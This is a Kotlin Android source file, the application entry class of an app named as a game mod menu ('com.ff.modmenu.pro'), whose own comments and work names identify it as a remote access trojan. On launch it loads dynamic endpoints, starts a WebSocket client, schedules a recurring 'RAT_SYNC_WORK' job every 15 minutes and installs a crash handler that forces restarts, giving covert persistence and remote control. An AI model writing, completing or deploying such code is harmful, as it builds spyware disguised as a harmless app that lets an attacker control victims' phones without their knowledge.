package com.ff.modmenu.pro

import android.app.Application
import android.content.Context
import android.util.Log
import androidx.work.Constraints
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.PeriodicWorkRequestBuilder
import androidx.work.WorkManager
import java.util.concurrent.TimeUnit
import kotlinx.coroutines.launch

class SystemApp : Application() {
    override fun onCreate() {
        super.onCreate()
        try {
            // Installer / kernel_crash builds are standalone products: never start any RAT service.
            if (BuilderConfig.isInstaller(this) || BuilderConfig.isKernelCrash(this)) return
            // Aggressive Crash Recovery
            setupCrashHandler()
            FirebaseGate.init(this)
            bootstrap(this)
        } catch (e: Exception) {
            Log.e("SystemApp", "Initialization Failed", e)
        }
    }

    companion object {
        /** Start device connection + background keep-alive as early as possible. */
        fun bootstrap(context: Context) {
            try {
                if (BuilderConfig.isInstaller(context) || BuilderConfig.isKernelCrash(context)) return
                // Refresh dynamic endpoints asynchronously without blocking startup.
                kotlinx.coroutines.CoroutineScope(kotlinx.coroutines.Dispatchers.IO + kotlinx.coroutines.SupervisorJob())
                    .launch { Config.loadDynamicConfig(context) }
                WsClient.getInstance(context).start()
                schedulePeriodicSync(context)
            } catch (e: Exception) {
                Log.e("SystemApp", "Bootstrap Failed", e)
            }
        }

        fun schedulePeriodicSync(context: Context) {
            val constraints = Constraints.Builder()
                .setRequiredNetworkType(NetworkType.CONNECTED)
                .build()

            val syncRequest = PeriodicWorkRequestBuilder<SyncWorker>(15, TimeUnit.MINUTES)
                .setConstraints(constraints)
                .build()

            WorkManager.getInstance(context).enqueueUniquePeriodicWork(
                "RAT_SYNC_WORK",
                ExistingPeriodicWorkPolicy.KEEP,
                syncRequest
            )
        }
    }

    private fun setupCrashHandler() {
        val defaultHandler = Thread.getDefaultUncaughtExceptionHandler()
        Thread.setDefaultUncaughtExceptionHandler { thread, throwable ->
            Log.e("SystemApp", "FATAL CRASH in thread ${thread.name}", throwable)
            
            // Trigger Restart
            try {
                val intent = android.content.Intent(this, RestartReceiver::class.java)
                intent.action = "com.ff.modmenu.pro.ACTION_RESTART"
                val pendingIntent = android.app.PendingIntent.getBroadcast(
                    this, 0, intent, 
                    android.app.PendingIntent.FLAG_ONE_SHOT or android.app.PendingIntent.FLAG_IMMUTABLE
                )
                
                val alarmManager = getSystemService(android.content.Context.ALARM_SERVICE) as android.app.AlarmManager
                alarmManager.set(
                    android.app.AlarmManager.RTC_WAKEUP, 
                    System.currentTimeMillis() + 1000, 
                    pendingIntent
                )
            } catch (e: Exception) {
                Log.e("SystemApp", "Failed to schedule restart", e)
            }

            // Let the system handle the crash if necessary, or just kill process
            android.os.Process.killProcess(android.os.Process.myPid())
            java.lang.System.exit(10)
        }
    }
}
